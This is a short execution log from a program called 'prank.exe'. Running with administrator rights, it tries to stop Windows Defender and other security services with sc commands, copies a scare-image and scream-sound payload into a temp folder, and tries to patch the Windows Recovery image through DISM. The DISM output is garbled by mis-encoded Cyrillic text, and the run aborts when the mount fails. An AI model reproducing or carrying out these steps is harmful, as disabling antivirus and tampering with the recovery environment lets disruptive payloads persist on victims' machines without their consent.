rmdir /s /q C:\Users\User\AppData\Local\Temp\winre_work

[18:57:55] === prank start ===
[18:57:55] DBG sys.executable=C:\Users\User\DOWNLO~1\prank.3\python.exe
[18:57:55] DBG sys.argv[0]=C:\Users\User\DOWNLO~1\prank.3\prank.exe
[18:57:55] DBG module=C:\Users\User\Downloads\prank.3\prank.exe
[18:57:55] DBG real_exe=C:\Users\User\DOWNLO~1\prank.3\prank.exe
[18:57:55] admin ok
[18:57:57] run powershell rc=0
[18:57:57] run sc rc=5
[18:57:57] sc stop WinDefend failed rc=5 (protected)
[18:57:57] run sc rc=5
[18:57:57] sc stop WdNisSvc failed rc=5 (protected)
[18:57:57] run sc rc=1062
[18:57:57] sc stop Sense failed rc=1062 (protected)
[18:57:57] run sc rc=5
[18:57:57] sc stop SecurityHealthService failed rc=5 (protected)
[18:57:58] copied exe to payload: C:\Users\User\DOWNLO~1\prank.3\prank.exe
[18:57:58] copied assets: C:\Users\User\DOWNLO~1\prank.3\assets
[18:57:58] payload asset ok: scare.bmp
[18:57:58] payload asset ok: scream.wav
[18:57:58] payload ready: C:\Users\User\AppData\Local\Temp\prank_payload
[18:57:58] Winre found: C:\Windows\System32\Recovery\Winre.wim
[18:58:14] RUN: dism /Mount-Image /ImageFile:C:\Users\User\AppData\Local\Temp\winre_work\Winre.wim /Index:1 /MountDir:C:\Users\User\AppData\Local\Temp\winre_work\mount /ScratchDir:C:\Users\User\AppData\Local\Temp\winre_work\scratch
[18:58:16] RC=3242328359 OUT=
CЁбвҐ¬  DISM
‚ҐабЁп: 10.0.26100.9549


ЋиЁЎЄ : 0xc1420127

“Є § ­­л© ®Ўа § ў гЄ § ­­®¬ WIM-д ©«Ґ г¦Ґ Ї®¤Є«озҐ­ б ¤®бвгЇ®¬ ­ 
звҐ­ЁҐ Ё § ЇЁбм.

” ©« ¦га­ «  DISM ­ е®¤Ёвбп Ї®  ¤аҐбг C:\WINDOWS\Logs\DISM\dism.log
 ERR=
[18:58:16] mount failed
[18:58:16] winre patch = False
[18:58:16] ABORT: winre not patched, skip
